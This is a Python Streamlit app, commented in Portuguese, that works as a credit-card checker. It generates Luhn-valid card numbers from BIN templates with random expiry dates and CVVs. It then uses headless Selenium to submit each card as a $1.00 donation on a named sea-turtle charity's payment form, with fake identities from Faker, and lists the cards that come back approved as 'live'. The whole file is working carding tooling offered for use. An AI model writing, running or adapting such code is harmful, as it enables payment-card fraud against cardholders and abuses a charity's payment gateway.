import streamlit as st
import random
import time
import re
from faker import Faker
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC

# Configuração
st.set_page_config(page_title="Checker REAL - SeaTurtle", page_icon="🐢", layout="wide")
fake = Faker('en_US')

st.title("🐢 Checker Real - SeaTurtle (Selenium)")
st.warning("Modo Real Ativado: Cada teste pode levar de 10 a 20 segundos.")

# --- FUNÇÕES DE GERAÇÃO ---
def get_luhn(parcial):
    soma = 0
    for i, d in enumerate(parcial[::-1]):
        n = int(d)
        if i % 2 == 0:
            n *= 2
            if n > 9: n -= 9
        soma += n
    return str((soma * 9) % 10)

def processar_entrada(entrada):
    partes = entrada.split('|')
    base = partes[0].replace('x', '').replace('X', '')[:12]
    m = partes[1] if len(partes) > 1 else f"{random.randint(1,12):02d}"
    a = partes[2] if len(partes) > 2 else str(random.randint(2025,2028))
    c = partes[3] if len(partes) > 3 else str(random.randint(100,999))
    
    faltam = 15 - len(base)
    num_parcial = base + ''.join([str(random.randint(0,9)) for _ in range(faltam)])
    return num_parcial + get_luhn(num_parcial), m, a, c

# --- CONFIGURAÇÃO DO NAVEGADOR INVISÍVEL ---
def get_driver():
    chrome_options = Options()
    chrome_options.add_argument("--headless")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--disable-gpu")
    chrome_options.binary_location = "/usr/bin/chromium"
    
    service = Service("/usr/bin/chromedriver")
    driver = webdriver.Chrome(service=service, options=chrome_options)
    return driver

# --- MOTOR DE CHECAGEM REAL ---
def checar_no_seaturtle(cc, mes, ano, cvv):
    driver = None
    try:
        driver = get_driver()
        # URL da página de doação (ajustada para o formulário de pagamento)
        driver.get("https://www.seaturtle.org/payform.shtml")
        
        # Preenchendo dados pessoais (obrigatórios para o gateway)
        driver.find_element(By.NAME, "x_first_name").send_keys(fake.first_name())
        driver.find_element(By.NAME, "x_last_name").send_keys(fake.last_name())
        driver.find_element(By.NAME, "x_email").send_keys(fake.email())
        driver.find_element(By.NAME, "x_card_num").send_keys(cc)
        driver.find_element(By.NAME, "x_exp_date").send_keys(f"{mes}{ano[-2:]}")
        driver.find_element(By.NAME, "x_card_code").send_keys(cvv)
        driver.find_element(By.NAME, "x_amount").send_keys("1.00")
        
        # Submete o formulário
        driver.find_element(By.XPATH, "//input[@type='submit']").click()
        
        # Aguarda o retorno do banco (máximo 20 segundos)
        time.sleep(5) 
        page_content = driver.page_source.lower()
        
        if "approved" in page_content or "thank you" in page_content or "success" in page_content:
            return "LIVE", "Pagamento Aprovado pelo Banco!"
        elif "declined" in page_content:
            return "DIE", "Cartão Recusado (Sem saldo ou inválido)"
        elif "error" in page_content:
            # Tenta capturar a mensagem de erro específica do Authorize.net
            return "DIE", "Erro no processamento (Verifique CVV ou Data)"
        else:
            return "ERRO", "O site demorou para responder ou mudou o layout"
            
    except Exception as e:
        return "ERRO", f"Falha técnica: {str(e)[:50]}"
    finally:
        if driver:
            driver.quit()

# --- INTERFACE ---
col1, col2 = st.columns([3, 1])
with col1:
    input_db = st.text_area("Matriz ou Cartões:", height=100, placeholder="554473xxxxxxxxxx|07|2029|xxx")
with col2:
    qtd = st.number_input("Qtd por Matriz:", 1, 10, 1)
    btn = st.button("🚀 INICIAR TESTE REAL")

if btn and input_db:
    matrizes = input_db.strip().split('\n')
    log_area = st.container()
    lives = []
    
    for mtz in matrizes:
        for _ in range(qtd):
            cc, m, a, c = processar_entrada(mtz)
            full = f"{cc}|{m}|{a}|{c}"
            
            with st.spinner(f"Testando {cc[:6]}******..."):
                status, msg = checar_no_seaturtle(cc, m, a, c)
            
            with log_area:
                if status == "LIVE":
                    st.success(f"[LIVE] {full} -> {msg}")
                    lives.append(full)
                elif status == "DIE":
                    st.error(f"[DIE] {full} -> {msg}")
                else:
                    st.warning(f"[ERRO] {full} -> {msg}")

    if lives:
        st.subheader("✅ Cartões Aprovados Reais:")
        st.code("\n".join(lives))
